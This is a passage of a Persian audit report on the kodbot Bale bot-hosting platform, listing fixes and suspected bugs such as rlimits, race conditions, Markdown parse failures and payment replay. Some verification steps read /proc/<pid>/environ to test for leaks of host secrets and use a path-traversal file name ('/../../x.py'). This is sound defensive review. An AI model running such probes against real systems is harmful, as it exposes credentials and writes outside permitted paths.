- **وضعیت فعلی:** is_admin در هر فراخوانی یک اتصال DB باز می‌کند و admin_settings را می‌خواند (چند بار در هر آپدیت).
- **ضعف یا فرصت بهبود:** هزینه‌ی تکراری در مسیرهای پرتکرار.
- **راهکار پیشنهادی:** کش درون‌حافظه با invalidation صریح در نوشتن extra_admin_ids (بعد از G7-01).
- **مزیت مورد انتظار:** کاهش بار DB بدون تغییر رفتار.
- **وضعیت اجرا:** 🟡 رفع جزئی

### H-47 — پیکربندی یک‌باره‌ی SQLite و ایندکس‌های پرکاربرد

- **اولویت:** اختیاری | **منبع:** G7-H07
- **فایل یا ماژول مرتبط:** `kodbot/db/connection.py`, `kodbot/db/schema.py`
- **وضعیت فعلی:** PRAGMA journal_mode=WAL روی هر اتصال اجرا می‌شود؛ busy_timeout=5000 با timeout=10 ناسازگار است؛ روی deployed_bots(user_id,status)، library_installs(user_id,status)، payments(created_at) ایندکس نیست.
- **ضعف یا فرصت بهبود:** کار اضافه در هر اتصال و scan کامل جدول در کوئری‌های پرتکرار (check_plan_limit، آمار).
- **راهکار پیشنهادی:** WAL یک بار در init_db؛ busy_timeout هم‌راستا با timeout؛ CREATE INDEX IF NOT EXISTS برای ستون‌های پرکاربرد (افزایشی و سازگار).
- **مزیت مورد انتظار:** کارایی پایدارتر با رشد داده.
- **وضعیت اجرا:** ✅ رفعشده

### H-48 — مدیریت rate limit (429) در api

- **اولویت:** اختیاری | **منبع:** G7-H09
- **فایل یا ماژول مرتبط:** `kodbot/bale/client.py`
- **وضعیت فعلی:** api هیچ retry/backoff برای 429/5xx ندارد.
- **ضعف یا فرصت بهبود:** در پخش پیام و اعلان‌های گروهی، پیام‌ها بی‌صدا گم می‌شوند.
- **راهکار پیشنهادی:** برای 429 با parameters.retry_after یک بار (با سقف زمانی) صبر و تکرار؛ بدون retry برای متدهای غیر idempotent جز 429.
- **مزیت مورد انتظار:** تحویل مطمئن‌تر پیام‌ها.
- **وضعیت اجرا:** ✅ رفعشده

### H-49 — پاک‌سازی دوره‌ای MEDIA_DIR

- **اولویت:** اختیاری | **منبع:** G7-H10
- **فایل یا ماژول مرتبط:** `kodbot/media/server.py`
- **وضعیت فعلی:** فایل‌های رسانه هرگز حذف نمی‌شوند.
- **ضعف یا فرصت بهبود:** رشد بی‌پایان دیسک Volume.
- **راهکار پیشنهادی:** حذف فایل‌های قدیمی‌تر از N روز در شروع برنامه/زمان‌بند (قابل تنظیم با env).
- **مزیت مورد انتظار:** جلوگیری از پر شدن دیسک.
- **وضعیت اجرا:** ✅ رفعشده

### H-50 — شکست صریح مهاجرت‌های init_db

- **اولویت:** اختیاری | **منبع:** G7-H11
- **فایل یا ماژول مرتبط:** `kodbot/db/schema.py`
- **وضعیت فعلی:** خطای هر migration فقط log.warning می‌شود و برنامه بدون ستون‌های لازم ادامه می‌دهد.
- **ضعف یا فرصت بهبود:** خطاهای بعدی در زمان اجرا مبهم و پراکنده ظاهر می‌شوند.
- **راهکار پیشنهادی:** خطای migration با log.error ثبت و (به‌جز «duplicate column») استارت متوقف شود.
- **مزیت مورد انتظار:** تشخیص زودهنگام مشکل دیتابیس.
- **وضعیت اجرا:** 🟡 رفع جزئی

### H-51 — ارسال مستقیم بایت‌های تصویر بدون فایل موقت و محدودیت حجم پاسخ

- **اولویت:** اختیاری | **منبع:** G8-H04
- **فایل یا ماژول مرتبط:** `kodbot/handlers/fun.py`
- **وضعیت فعلی:** پاسخ gstatic کامل در حافظه، سپس در LOGS_DIR (Volume) نوشته و دوباره خوانده می‌شود؛ نام فایل بر اساس user_id و ثانیه است.
- **ضعف یا فرصت بهبود:** I/O غیرضروری روی Volume، احتمال تداخل نام در درخواست‌های همزمان یک کاربر، نبود سقف حجم.
- **راهکار پیشنهادی:** ارسال files={'sticker': ('emoji.png', r.content)} مستقیم و بررسی سقف len(r.content).
- **مزیت مورد انتظار:** حذف I/O دیسک و ساده‌تر شدن کد.
- **وضعیت اجرا:** ✅ رفعشده

### H-52 — قفل‌کردن نسخه‌ی وابستگی‌ها

- **اولویت:** اختیاری | **منبع:** G8-H07
- **فایل یا ماژول مرتبط:** `requirements.txt`
- **وضعیت فعلی:** requests و beautifulsoup4 بدون نسخه.
- **ضعف یا فرصت بهبود:** بیلد غیرقابل‌تکرار روی Railway و احتمال شکستن با نسخه‌ی جدید.
- **راهکار پیشنهادی:** تعیین بازه‌ی نسخه (مثلاً requests>=2.31,<3) بر اساس نسخه‌ی مستقر فعلی.
- **مزیت مورد انتظار:** بیلد قابل‌پیش‌بینی.
- **وضعیت اجرا:** 🟡 رفع جزئی

### H-53 — عدم فراخوانی شبکه داخل قفل سراسری دعوت

- **اولویت:** اختیاری | **منبع:** G8-H08
- **فایل یا ماژول مرتبط:** `kodbot/services/invites.py`
- **وضعیت فعلی:** activate_user (send_message با timeout ۳۰ ثانیه) و add_points داخل _invite_lock اجرا می‌شوند.
- **ضعف یا فرصت بهبود:** کندی Bale همه‌ی /start های دارای دعوت را سریالی و معطل می‌کند.
- **راهکار پیشنهادی:** انجام بخش DB به‌صورت اتمیک (UPDATE ... WHERE invited_by IS NULL) و ارسال پیام بیرون از قفل؛ در این صورت خود قفل هم غیرضروری می‌شود.
- **مزیت مورد انتظار:** کاهش تاخیر و حذف قفل پروسه‌ای.
- **وضعیت اجرا:** ✅ رفعشده

### H-54 — استفاده از منبع تصادفی امن برای قرعه‌کشی و کدها

- **اولویت:** اختیاری | **منبع:** G8-H09
- **فایل یا ماژول مرتبط:** `kodbot/handlers/libraries.py`, `kodbot/services/discounts.py`, `kodbot/services/lottery.py`
- **وضعیت فعلی:** random.shuffle/random.choices برای قرعه‌کشی، کد تخفیف و کد پیگیری.
- **ضعف یا فرصت بهبود:** PRNG قابل پیش‌بینی برای مقادیری که نقش راز/عدالت دارند.
- **راهکار پیشنهادی:** secrets.SystemRandom().shuffle و secrets.choice (کتابخانه‌ی استاندارد).
- **مزیت مورد انتظار:** عدالت قابل‌دفاع و غیرقابل‌حدس بودن کدها.
- **وضعیت اجرا:** ✅ رفعشده

## ۶. مشکلات مشکوک و نیازمند بررسی بیشتر

> شواهد کافی برای تأیید یا رد این موارد وجود ندارد؛ **باگ قطعی گزارش نشدهاند**.

### S-01 — RLIMIT_AS برابر ۱.۵ برابر حافظه‌ی پلن احتمالاً برای ربات‌های عادی بیش از حد تنگ است
- **فایل/محل:** `kodbot/services/hosting/process.py` — _apply_resource_limits (L135-L136) | **بخش:** G1
- **توضیح:** RLIMIT_AS حافظه‌ی مجازی را محدود می‌کند نه RSS. برای پلن free این مقدار 75MB است؛ هر thread در glibc حدود 8MB پشته‌ی مجازی و arenaهای malloc تا 64MB رزرو می‌کنند، پس ربات‌های asyncio/aiohttp یا کتابخانه‌های سنگین ممکن است با MemoryError یا can't start new thread بالا نیایند.
- **چرا تأیید نشده:** sandbox اجرای subprocess را مسدود می‌کند و نمی‌توان VSZ واقعی یک ربات نمونه را زیر این rlimit اندازه گرفت.
- **روش بررسی:** روی لینوکس: prlimit --as=78643200 python -c 'import requests, threading; [threading.Thread(target=lambda: None).start() for _ in range(8)]' و یک ربات نمونه‌ی python-telegram-bot/bale را اجرا و نتیجه را مشاهده کنید.

### S-02 — RLIMIT_NPROC به ازای uid است، نه به ازای پروسه
- **فایل/محل:** `kodbot/services/hosting/process.py` — _apply_resource_limits (L140) | **بخش:** G1
- **توضیح:** در لینوکس RLIMIT_NPROC تعداد کل thread/پروسه‌های همان uid را می‌شمارد. اگر کدبات root باشد این محدودیت نادیده گرفته می‌شود (محافظت fork bomb بی‌اثر)؛ اگر non-root باشد، چون کدبات و همه‌ی ربات‌ها هم‌uid هستند، با بیش از ۶۴ thread کل، ربات‌ها نمی‌توانند thread بسازند.
- **چرا تأیید نشده:** uid اجرای واقعی در Railway مشخص نیست (Dockerfile در پروژه نیست) و امکان آزمایش در sandbox نیست.
- **روش بررسی:** در محیط Railway: id -u و cat /proc/<pid ربات>/limits؛ سپس در ربات نمونه ۱۰۰ thread بسازید.

### S-03 — بن‌بست احتمالی preexec_fn در پروسه‌ی چندنخی
- **فایل/محل:** `kodbot/services/hosting/process.py` — _apply_resource_limits (L146-L150) | **بخش:** G1
- **توضیح:** در صورت شکست setrlimit، فرزند پس از fork log.warning صدا می‌زند؛ اگر قفل handler لاگ در لحظه‌ی fork توسط thread دیگری گرفته شده باشد، فرزند قبل از exec بن‌بست می‌شود و Popen والد منتظر می‌ماند (watchdog یا قفل ربات گیر می‌کند).
- **چرا تأیید نشده:** نیازمند شکست واقعی setrlimit هم‌زمان با نگه‌داشتن قفل logging است؛ در sandbox قابل بازتولید نیست.
- **روش بررسی:** آزمون استرس روی لینوکس با setrlimit شکست‌خورده‌ی عمدی (مثلاً hard limit پایین‌تر) و چند thread که مداوم لاگ می‌نویسند.

### S-04 — پرچم پلن auto_recovery توسط watchdog نادیده گرفته می‌شود
- **فایل/محل:** `kodbot/tasks/watchdog.py` — watchdog_monitor (L25-L90) | **بخش:** G1
- **توضیح:** پلن free دارای auto_recovery=False است ولی watchdog همه‌ی ربات‌های running را بدون توجه به پلن ری‌استارت می‌کند؛ این پرچم هیچ‌جا خوانده نمی‌شود.
- **چرا تأیید نشده:** معلوم نیست این یک قابلیت تبلیغ‌شده‌ی محدود به پلن است یا داده‌ی بلااستفاده؛ تغییر آن رفتار فعلی کاربران رایگان را عوض می‌کند.
- **روش بررسی:** بررسی متن تبلیغاتی/مقایسه‌ی پلن‌ها و تصمیم مالک محصول.

### S-05 — پیام‌های Markdown با نام ربات دارای _ ممکن است توسط بله رد شوند
- **فایل/محل:** `kodbot/services/hosting/process.py` — start_bot_process (L104-L108, L180-L182, L193)؛ watchdog.py (L80-L84) | **بخش:** G1
- **توضیح:** نام ربات می‌تواند _ داشته باشد (regex [\w\-]) و بدون escape داخل *...* با parse_mode=Markdown ارسال می‌شود؛ تعداد فرد _ می‌تواند باعث خطای parse و از دست رفتن اعلان شود.
- **چرا تأیید نشده:** رفتار parser مارک‌داون بله مستند نیست و نمی‌توان با API واقعی آزمایش کرد.
- **روش بررسی:** ارسال پیام آزمایشی با متن '*my_bot*' به یک ربات تست بله و بررسی پاسخ ok.

### S-06 — پروسه‌های ربات زنده پس از ری‌استارت پروسه‌ی کدبات (خارج از Railway) تکراری می‌شوند
- **فایل/محل:** `kodbot/tasks/watchdog.py` — watchdog_monitor (L36-L71) | **بخش:** G1
- **توضیح:** پس از ری‌استارت کدبات bot_processes خالی است؛ watchdog هر ربات running را کرش‌کرده فرض می‌کند و بدون بررسی/کشتن پروسه‌ی قبلی (که به‌خاطر setsid ممکن است زنده مانده باشد) نمونه‌ی جدید می‌سازد.
- **چرا تأیید نشده:** در Railway با ری‌استارت کانتینر همه‌ی پروسه‌ها می‌میرند؛ فقط در استقرار روی VPS/systemd یا ری‌استارت درون کانتینر رخ می‌دهد.
- **روش بررسی:** اجرای محلی، استقرار یک ربات، kill فقط پروسه‌ی کدبات و اجرای دوباره؛ سپس ps برای دو نمونه.

### S-07 — ردیف‌های فروشگاه ربات (featured_bots / bot_store_submissions) پس از حذف ربات باقی می‌مانند
- **فایل/محل:** `kodbot/services/hosting/lifecycle.py` — delete_bot_service (L191-L195) | **بخش:** G1
- **توضیح:** delete_bot_service فقط bot_env_vars، bot_backups و deployed_bots را حذف می‌کند؛ آگهی‌های فروشگاه برای bot_id حذف‌شده همچنان نمایش داده می‌شوند.
- **چرا تأیید نشده:** ممکن است آگهی فروشگاه عمداً مستقل از میزبانی باشد (ربات بله ممکن است جای دیگر میزبانی شود).
- **روش بررسی:** بررسی نیازمندی محصول و نحوه‌ی نمایش در handlers/community/bot_store.py.

### S-08 — خواندن محیط میزبان از /proc توسط ربات کاربر
- **فایل/محل:** `kodbot/services/hosting/env_vars.py` — build_bot_env (L148-L163) | **بخش:** G2
- **توضیح:** ربات کاربر با همان uid اجرا می‌شود و احتمالاً می‌تواند /proc/<pid میزبان>/environ را بخواند؛ در آن صورت حذف اسرار در build_bot_env به‌تنهایی محافظت نمی‌کند و شدت عملی G2-01 تا حدی به همین بستگی دارد.
- **چرا تأیید نشده:** در sandbox امکان اجرای پروسه و بررسی /proc روی Railway وجود ندارد.
- **روش بررسی:** در محیط staging روی Railway یک ربات آزمایشی که open('/proc/1/environ') و open(f'/proc/{os.getppid()}/environ') را بخواند مستقر و خروجی بررسی شود.

### S-09 — مسابقه در finalize_staged_project با پوشه‌ی خالیِ هم‌نام
- **فایل/محل:** `kodbot/services/hosting/staging.py` — finalize_staged_project (L229-L236) | **بخش:** G2
- **توضیح:** os.rename در لینوکس روی پوشه‌ی مقصد خالیِ موجود موفق می‌شود؛ اگر دو استقرار هم‌نام همزمان از یک کاربر (bot_name_exists و INSERT اتمیک نیستند) یک مسیر را از allocate_bot_dir بگیرند، ممکن است دو ردیف به یک پوشه اشاره کنند.
- **چرا تأیید نشده:** نیاز به دو callback همزمان deploy_submit با نام یکسان در بازه‌ی میلی‌ثانیه‌ای؛ بازتولید نشد.
- **روش بررسی:** با harness دو ترد handle_deploy_submit با state یکسان و Barrier اجرا و file_path ردیف‌ها مقایسه شود؛ رفع احتمالی: os.mkdir اتمیک مقصد در allocate_bot_dir و انتقال محتوا.

### S-10 — استثنای _stop_for_maintenance بیرون از try در apply_bot_update
- **فایل/محل:** `kodbot/services/hosting/updates.py` — _apply_bot_update_locked (L94) | **بخش:** G2
- **توضیح:** اگر _terminate_bot_process/_set_bot_fields خطا دهد، استثنا از apply_bot_update بیرون می‌رود؛ _do_apply_update_request آن را نمی‌گیرد و درخواست در 'processing' و pending_dir باقی می‌ماند و ادمین پیامی نمی‌گیرد.
- **چرا تأیید نشده:** _terminate_bot_process خطاها را داخلی می‌گیرد؛ فقط خطای DB (قفل طولانی) محتمل است و بازتولید نشد.
- **روش بررسی:** با patch کردن _set_bot_fields برای پرتاب sqlite3.OperationalError و فراخوانی _do_apply_update_request وضعیت ردیف بررسی شود.

### S-11 — شکست ارسال پیام Markdown برای نام ربات حاوی آندرلاین
- **فایل/محل:** `kodbot/handlers/hosting/common.py` — _notify_owner_of_admin_action (L70-L75) و پیام‌های مشابه با *{bot_name}* | **بخش:** G3
- **توضیح:** bot_name می‌تواند '_' داشته باشد (regex [\w-]) و در Markdown قدیمی تلگرام یک '_' بی‌جفت باعث خطای parse و عدم ارسال می‌شود؛ send_message در این مسیرها fallback ندارد.
- **چرا تأیید نشده:** رفتار parser مارک‌داون بله با '_' داخل *...* تأیید نشده است.
- **روش بررسی:** در محیط تست بله پیامی با متن *my_bot* و parse_mode=Markdown ارسال و پاسخ ok بررسی شود.

### S-12 — خروجی ZIP برای ربات‌های قدیمی با پوشه‌ی مشترک یا file_path مستقیم در BOTS_DIR
- **فایل/محل:** `kodbot/handlers/hosting/bots.py` — handle_bot_full_export (L125-L130) | **بخش:** G3
- **توضیح:** bot_dir برابر Path(file_path).parent است و برخلاف delete_bot_service هیچ بررسی‌ای برای برابری با BOTS_DIR یا اشتراک پوشه با ربات دیگر ندارد؛ اگر داده‌ی قدیمی چنین مسیری داشته باشد، export فایل‌های ربات‌های دیگر را هم شامل می‌شود.
- **چرا تأیید نشده:** در کد فعلی مسیر ساخت پوشه همیشه زیرپوشه‌ی یکتا است؛ وجود چنین ردیف‌های قدیمی در داده‌ی واقعی مشخص نیست (منطق folder_shared در lifecycle فقط نشان می‌دهد که احتمالش در نظر گرفته شده).
- **روش بررسی:** روی نسخه‌ای از DB (نه DB واقعی) کوئری file_pathها گرفته و بررسی شود آیا parent برابر BOTS_DIR یا بین چند ربات (به‌ویژه از کاربران مختلف) مشترک است.

### S-13 — ثبت هم‌زمان دو درخواست آپدیت برای یک ربات (صاحب و مدیر)
- **فایل/محل:** `kodbot/handlers/hosting/update.py` — handle_bot_update_submit (L118-L120 و L158-L167) | **بخش:** G3
- **توضیح:** بررسی _pending_update_for_bot و INSERT اتمیک نیستند؛ صاحب و مدیر (هر یک با state خود) می‌توانند هم‌زمان ثبت کنند و دو درخواست باز یا یک آپدیت مستقیم مدیر و یک درخواست قدیمی‌تر صاحب ایجاد شود که بعداً نسخه‌ی کهنه را اعمال کند.
- **چرا تأیید نشده:** پنجره‌ی زمانی کوچک است و سناریوی عملی نیازمند هم‌زمانی دقیق است؛ به‌صورت پویا آزمایش نشد.
- **روش بررسی:** با هارنس دو handle_bot_update_submit را در دو thread با patch تأخیر روی shutil.move اجرا و تعداد ردیف‌های deploy_update باز را شمرد.

### S-14 — joined_channel بدون بررسی عضویت، channel_joined=1 ثبت می‌کند
- **فایل/محل:** `kodbot/handlers/routes/community.py` — route_callback joined_channel (L100-L108) | **بخش:** G4
- **توضیح:** پرچم channel_joined بدون getChatMember تنظیم می‌شود؛ services/invites.process_invite (L40) فعال‌سازی خودکار inviter را به همین پرچم وابسته کرده است، پس ممکن است کاربری بدون عضویت واقعی is_active=1 بگیرد.
- **چرا تأیید نشده:** is_active_user و check_activation در هر بار استفاده verify_required_channels را دوباره اجرا می‌کنند؛ اثر عملی به این بستگی دارد که آیا مسیری is_active خام را بدون verify می‌خواند.
- **روش بررسی:** ripgrep روی is_active و channel_joined در kodbot و بررسی اینکه کدام مسیرها بدون is_active_user/check_activation به is_active تکیه می‌کنند؛ سناریوی harness: کاربر بدون عضویت joined_channel بزند و سپس با دعوت‌ها activate شود.

### S-15 — پوشه‌ی ربات رد‌شده پاک نمی‌شود
- **فایل/محل:** `kodbot/handlers/routes/admin.py` — route_state reject_deploy_reason (L397-L414) | **بخش:** G4
- **توضیح:** handle_deploy_submit پروژه را از staging به پوشه‌ی نهایی منتقل می‌کند؛ رد درخواست فقط status را rejected می‌کند و فایل‌ها روی Volume باقی می‌مانند.
- **چرا تأیید نشده:** کاربر می‌تواند ربات rejected را از منوی خود حذف کند (delete_bot_service پوشه را پاک می‌کند) و ممکن است نگه‌داری برای بازبینی عمدی باشد.
- **روش بررسی:** بررسی services/hosting/lifecycle و watchdog برای پاک‌سازی رکوردهای rejected؛ پرسش از مالک درباره‌ی سیاست نگه‌داری.

### S-16 — اعمال شرط فعال‌سازی فقط روی deploy_new و install_lib
- **فایل/محل:** `kodbot/handlers/routes/hosting.py` — route_callback (L59-L156) و سایر routes | **بخش:** G4
- **توضیح:** کاربر غیرفعال (دعوت ناکافی/خروج از کانال) با callback دست‌ساز به دستیار وب، فروشگاه، تیکت، بازو استور، کتابخانه‌ی اختصاصی و ادامه‌ی جریان‌های میزبانی (deploy_submit، bot_update و ...) دسترسی دارد؛ router فقط برای پیام متنی بدون state منوی فعال‌سازی نشان می‌دهد.
- **چرا تأیید نشده:** دامنه‌ی مورد انتظار گیت فعال‌سازی مستند نیست؛ شاید عمداً فقط برای عملیات پرهزینه اعمال شده باشد.
- **روش بررسی:** بررسی ui/menus.main_menu برای کاربر غیرفعال و مستندات قبلی (ARCHITECTURE.md/LEGACY_MAP)؛ تأیید سیاست با مالک.

### S-17 — دوبار اجرای قرعه‌کشی با دو کلیک سریع do_draw
- **فایل/محل:** `kodbot/handlers/routes/admin.py` — route_callback do_draw (L281-L284) | **بخش:** G4
- **توضیح:** با ۱۶ نخ هم‌زمان، دو کلیک سریع ادمین می‌تواند draw_lottery را دو بار هم‌زمان اجرا کند.
- **چرا تأیید نشده:** پیاده‌سازی services/lottery.draw_lottery (خارج از این بخش) خوانده نشد تا وجود به‌روزرسانی اتمیک status بررسی شود.
- **روش بررسی:** خواندن services/lottery.draw_lottery؛ آزمون harness با دو نخ هم‌زمان روی یک قرعه‌کشی فعال و شمارش برندگان/پیام‌ها.

### S-18 — Markdown نامعتبر در محتوای کاربر ممکن است ارسال یا ویرایش پیام‌های پنل مدیر را شکست دهد
- **فایل/محل:** `kodbot/handlers/admin/users.py` — handle_admin_user_detail (L166-L177)، handle_admin_search_user (L126-L139)؛ همچنین tickets.handle_admin_view_ticket (L51-L57)، bots.handle_admin_bot_detail (L86-L93)، requests.handle_view_request (L65-L67)، bot_store.handle_admin_botstore_review (L58-L66)، content.handle_admin_edit_help_guide (L98, برش ۲۰۰ کاراکتری) | **بخش:** G5
- **توضیح:** مقادیر کاربر مثل یوزرنیم‌های رایج با _ (مثلاً @john_doe)، نام ربات مثل my_bot داخل *…*، و متن تیکت یا درخواست با ` یا *، بدون escape در پیام parse_mode=Markdown قرار می‌گیرند. preview راهنما هم وسط موجودیت Markdown بریده می‌شود. اگر بله مثل تلگرام 400 «can't parse entities» برگرداند، مدیر جزئیات آن کاربر، تیکت یا درخواست را نمی‌بیند و api() فقط خطا را لاگ می‌کند.
- **چرا تأیید نشده:** رفتار parser Markdown در Bot API بله در sandbox قابل آزمایش نیست (تماس با API واقعی ممنوع است) و مستند رسمی آن در دسترس نبود.
- **روش بررسی:** در محیط تست با یک توکن آزمایشی، sendMessage با text='*my_bot* @a_b `x' و parse_mode=Markdown بفرستید و ok/description پاسخ را ببینید.

### S-19 — قفل درخواست بازو استور پیش از نوشتن DB ثبت می‌شود و اگر نوشتن شکست بخورد، درخواست برای همیشه قفل می‌ماند
- **فایل/محل:** `kodbot/handlers/admin/bot_store.py` — handle_botstore_approve (L85-L94)، handle_botstore_reject (L123-L128) | **بخش:** G5
- **توضیح:** _mark_locked در تراکنش جداگانه commit می‌شود. اگر UPDATE یا INSERT بعدی (مثلاً IntegrityError یا database is locked) شکست بخورد، submission در وضعیت pending می‌ماند ولی هر تلاش بعدی پیام «قبلاً توسط مدیر دیگری پردازش شده» می‌گیرد.
- **چرا تأیید نشده:** در حالت عادی خطای نوشتن رخ نمی‌دهد. بازتولید فقط با تزریق خطا ممکن است و احتمال وقوعش پایین است.
- **روش بررسی:** در Harness، conn.execute را برای INSERT INTO featured_bots طوری patch کنید که sqlite3.OperationalError بدهد. سپس botstore_approve را دو بار صدا بزنید و وضعیت submission و پیام دوم را ببینید.

### S-20 — حذف رکورد کتابخانه توسط مدیر شاید با نیت محصول هم‌خوان نباشد (بسته نصب می‌ماند و approved_libraries دست نمی‌خورد)
- **فایل/محل:** `kodbot/handlers/admin/libraries.py` — handle_admin_delete_library (L78-L89) | **بخش:** G5
- **توضیح:** فقط ردیف library_installs حذف می‌شود. ردیف approved_libraries (که نصب خودکار بعدی را مجاز می‌کند) و خود بسته باقی می‌مانند. معلوم نیست مدیر با «حذف» قصد آزاد کردن سهمیه را دارد یا ممنوع کردن کتابخانه.
- **چرا تأیید نشده:** نیت محصول مستند نشده و نسخه‌ی قدیمی با pip uninstall (handle_admin_library_delete) به‌دلیل اشتراک مفسر خطرناک است.
- **روش بررسی:** از صاحب محصول بپرسید و جریان handlers/libraries.py را برای کتابخانه‌ی موجود در approved_libraries بعد از حذف رکورد اجرا کنید.

### S-21 — سخت‌گیری parser Markdown بله در برابر ورودی کاربر
- **فایل/محل:** `kodbot/handlers/community/profile.py` — handle_top_users (L94-L109)؛ همچنین bot_store.py L118-L126/L151-L157/L179-L185، editor.py L55-L61/L114-L120/L161-L167، tools.py L165-L167/L197-L203 | **بخش:** G6
- **توضیح:** اگر بله مانند تلگرام پیام با Markdown نامعتبر را رد کند، یک کاربر با نام حاوی '_' یا '*' نامتوازن می‌تواند صفحه‌ی «کاربران برتر» را برای همه از کار بیندازد؛ پیام بازبینی بازو استور/scrape به مدیران نرسد؛ و در editor چون state ورود کد خام قبل از edit_message تنظیم می‌شود، کاربر بدون دیدن هشدار در state بماند و پیام بعدی‌اش کل کد را جایگزین کند.
- **چرا تأیید نشده:** رفتار واقعی API بله در برابر Markdown نامعتبر در sandbox قابل آزمایش نیست (تماس با API واقعی ممنوع است).
- **روش بررسی:** در محیط آزمایشی با ربات تست، sendMessage با parse_mode=Markdown و متن 'a_b *c' ارسال و پاسخ ok/error بررسی شود.

### S-22 — امکان پرداخت چندباره‌ی یک پیام فاکتور یا پرداخت فاکتور فوروارد‌شده توسط کاربر دیگر در بله
- **فایل/محل:** `kodbot/handlers/commerce/subscription.py` — handle_pre_checkout (L175-L180)، handle_successful_payment (L183-L206) | **بخش:** G6
- **توضیح:** اگر بله (مثل تلگرام برای فاکتورهای فوروارد‌شده) اجازه دهد همان فاکتور چند بار یا توسط کاربر دیگری پرداخت شود، با pre_checkout فعلی همه پذیرفته می‌شوند و کد تخفیف شخصی در payload برای پرداخت‌کننده‌ی دیگر اعمال می‌شود (user_id داخل payload نادیده گرفته می‌شود).
- **چرا تأیید نشده:** معناشناسی دقیق فاکتور در درگاه بله مستند/قابل آزمایش در sandbox نیست.
- **روش بررسی:** در محیط تست درگاه بله: فوروارد پیام فاکتور به حساب دوم و تلاش برای پرداخت دوباره؛ بررسی رسیدن pre_checkout_query.

### S-23 — اجرای JavaScript مهاجم توسط cloudscraper (در صورت نصب)
- **فایل/محل:** `kodbot/services/web_scrape.py` — _extract_site_zip (L63-L68) | **بخش:** G6
- **توضیح:** اگر cloudscraper نصب باشد (اختیاری در requirements، یا نصب‌شده در همان محیط پایتون از طریق قابلیت نصب کتابخانه)، برای حل چالش‌های ضد ربات JS صفحه‌ی مهاجم را با یک interpreter (در نسخه‌های قدیمی js2py با سابقه‌ی sandbox escape) اجرا می‌کند.
- **چرا تأیید نشده:** وجود cloudscraper و نسخه/interpreter آن در محیط Railway معلوم نیست؛ مسیر نصب کتابخانه‌ی کاربر در محیط مشترک بررسی نشد (بخش دیگر).
- **روش بررسی:** در محیط deploy: `pip show cloudscraper js2py`؛ بررسی اینکه نصب کتابخانه‌ی کاربر در site-packages مشترک انجام می‌شود یا venv جدا.

### S-24 — path traversal احتمالی با file_name سند در ارسال کد چالش
- **فایل/محل:** `kodbot/handlers/routes/community.py` — route_state submit_challenge (L197-L231، save_path L209) | **بخش:** G6
- **توضیح:** save_path = BOTS_DIR / f'challenge_{id}_{user}_{file_name}' با file_name کنترل‌شده توسط کاربر ساخته می‌شود؛ اگر file_name شامل '/' و '..' باشد و پوشه‌ی میانی وجود داشته باشد، نوشتن خارج از BOTS_DIR ممکن است. همچنین challenge_id با active بودن چالش بررسی نمی‌شود.
- **چرا تأیید نشده:** مشخص نیست بله file_name حاوی '/' را عبور می‌دهد؛ و ترکیب پیشوند ثابت نیاز به وجود پوشه‌ای با نام 'challenge_<id>_<uid>_' دارد. فایل متعلق به بخش G4 است.
- **روش بررسی:** با harness پیام document با file_name='/../../x.py' شبیه‌سازی و مسیر نهایی resolve شود؛ و بررسی رفتار بله در ارسال نام فایل حاوی '/'.

### S-25 — نمایش «قیمت قبلی» ساختگی (۵٪ بیشتر) به‌صورت خط‌خورده
- **فایل/محل:** `kodbot/handlers/commerce/subscription.py` — handle_view_plan (L60-L63) | **بخش:** G6
- **توضیح:** fake_price = int(price * 1.05) به‌عنوان قیمت خط‌خورده نمایش داده می‌شود و تخفیفی وجود ندارد؛ ممکن است از نظر حقوق مصرف‌کننده/اعتماد مشکل‌ساز باشد.
- **چرا تأیید نشده:** تصمیم تجاری است، نه باگ فنی؛ نیاز به نظر صاحب محصول.
- **روش بررسی:** پرسش از صاحب محصول؛ در صورت عدم تأیید، حذف خط‌خورده.

### S-26 — مسیرهای بازو استور بعد از منو، فعال بودن کاربر را بررسی نمی‌کنند
- **فایل/محل:** `kodbot/handlers/community/bot_store.py` — handle_bot_store_candidate/pick/selected/submit/featured (L36-L185) | **بخش:** G6
- **توضیح:** فقط handle_bot_store_menu بررسی is_active_user دارد؛ بقیه با callback مستقیم در دسترس‌اند.
- **چرا تأیید نشده:** برای کاندید کردن به ربات running نیاز است که احتمالاً خودش مستلزم فعال بودن کاربر است؛ مشاهده‌ی منتخب‌ها هم داده‌ی عمومی است. اثر واقعی معلوم نیست.
- **روش بررسی:** بررسی اینکه آیا کاربر غیرفعال می‌تواند ربات running داشته باشد (مسیرهای G3).

### S-27 — answerCallbackQuery دوباره پس از پاسخ سراسری router؛ احتمالاً alertهای هندلرها نمایش داده نمی‌شوند
- **فایل/محل:** `kodbot/bale/client.py` — answer_callback (L51-L56)؛ handlers/router.py L57 | **بخش:** G7
- **توضیح:** router برای هر callback بلافاصله answer_callback(query['id']) خالی می‌فرستد و هندلرها بعداً answer_callback(..., text, True) می‌زنند. در Telegram فقط اولین پاسخ معتبر است؛ اگر بله هم همین‌طور باشد همه‌ی alertها (مثلاً «ابتدا ربات را فعال کنید!»، «✅ به عنوان مدیر افزوده شد.») گم می‌شوند.
- **چرا تأیید نشده:** رفتار Bot API بله برای پاسخ دوم مستند/قابل آزمایش در sandbox نیست.
- **روش بررسی:** روی یک ربات تست بله دو answerCallbackQuery متوالی با show_alert بفرستید و پاسخ دوم را بررسی کنید.

### S-28 — شکست ارسال پیام عضویت/خوش‌آمد به‌دلیل کاراکترهای Markdown در نام کاربر
- **فایل/محل:** `kodbot/ui/menus.py` — send_membership_prompt (L37-L50)؛ handlers/start.py L38-L49 | **بخش:** G7
- **توضیح:** full_name کاربر بدون escape داخل *...* با parse_mode=Markdown ارسال می‌شود و برخلاف hosting از _send_md_safe استفاده نمی‌شود؛ نام‌های دارای _ یا * یا ` ممکن است باعث رد پیام شوند و کاربر جدید هیچ پیام عضویتی نبیند.
- **چرا تأیید نشده:** رفتار parser Markdown بله برای entityهای نامتوازن در sandbox قابل آزمایش نیست (وجود _send_md_safe نشان می‌دهد بله برخی Markdownها را رد می‌کند).
- **روش بررسی:** ارسال sendMessage با متن '*ali_reza عزیز*' و parse_mode=Markdown به ربات تست بله.

### S-29 — زمان‌بند هفتگی با ساعت سرور (احتمالاً UTC) و اجرای تکراری پس از ری‌استارت
- **فایل/محل:** `kodbot/tasks/weekly.py` — weekly_scheduler (L14-L18) | **بخش:** G7
